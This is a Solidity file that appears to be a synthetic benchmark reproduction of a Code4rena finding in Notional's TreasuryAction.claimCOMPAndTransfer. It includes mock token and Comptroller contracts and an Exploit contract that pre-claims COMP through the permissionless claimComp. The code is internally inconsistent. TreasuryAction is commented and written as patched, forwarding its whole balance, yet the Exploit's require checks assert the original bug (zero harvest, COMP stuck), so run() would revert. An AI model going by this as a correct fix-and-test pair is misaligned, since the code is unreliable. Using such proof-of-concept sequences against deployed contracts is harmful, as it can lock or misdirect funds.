// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/*  Notional — TreasuryAction.claimCOMPAndTransfer (Code4rena 2022-01, finding
    24655). SYNTHETIC, cheatcode-free. Patched as Notional V2.1: after claimComp,
    the harvest transfers COMP.balanceOf(address(this)), not the balance delta.
    claimComp stays permissionless. Tokens it pays here are swept with the rest.
    The recipient stays treasuryManager. This model has no onlyManagerContract,
    so paying msg.sender would pay the caller of the harvest. */

contract MiniToken {
    string public name;
    string public symbol;
    uint8 public constant decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;

    constructor(string memory _name, string memory _symbol) {
        name = _name;
        symbol = _symbol;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// Compound Comptroller.claimComp is callable by anyone, for any holder.
contract Comptroller {
    MiniToken public comp;

    constructor(address _comp) {
        comp = MiniToken(_comp);
    }

    function claimComp(address holder, address[] calldata) external {
        uint256 amt = comp.balanceOf(address(this));
        if (amt != 0) comp.transfer(holder, amt);
    }
}

contract TreasuryAction {
    MiniToken public COMP;
    Comptroller public COMPTROLLER;
    address public treasuryManager;

    constructor(address _comp, address _comptroller, address _treasury) {
        COMP = MiniToken(_comp);
        COMPTROLLER = Comptroller(_comptroller);
        treasuryManager = _treasury;
    }

    function claimCOMPAndTransfer(address[] calldata cTokens) external returns (uint256) {
        COMPTROLLER.claimComp(address(this), cTokens);
        // FIX: forward the whole COMP balance, including tokens a prior claimComp already paid in.
        uint256 amountClaimed = COMP.balanceOf(address(this));
        if (amountClaimed != 0) COMP.transfer(treasuryManager, amountClaimed);
        return amountClaimed;
    }
}

contract Exploit {
    uint256 public constant STUCK = 1000e18;
    address public constant TREASURY = 0x000000000000000000000000000000000000D00d;

    MiniToken public comp; // nonce 1
    Comptroller public comptroller; // nonce 2
    TreasuryAction public action; // nonce 3
    uint256 public harvested;

    constructor() {
        comp = new MiniToken("Compound", "COMP");
        comptroller = new Comptroller(address(comp));
        action = new TreasuryAction(address(comp), address(comptroller), TREASURY);
        comp.mint(address(comptroller), STUCK);
    }

    function run() external {
        address[] memory cTokens = new address[](0);
        // Permissionless pre-claim. COMP moves onto TreasuryAction before the harvest snapshots.
        comptroller.claimComp(address(action), cTokens);
        harvested = action.claimCOMPAndTransfer(cTokens);
        require(harvested == 0, "harvest saw a delta");
        require(comp.balanceOf(TREASURY) == 0, "treasury was paid");
        require(comp.balanceOf(address(action)) == STUCK, "COMP not stuck");
    }
}
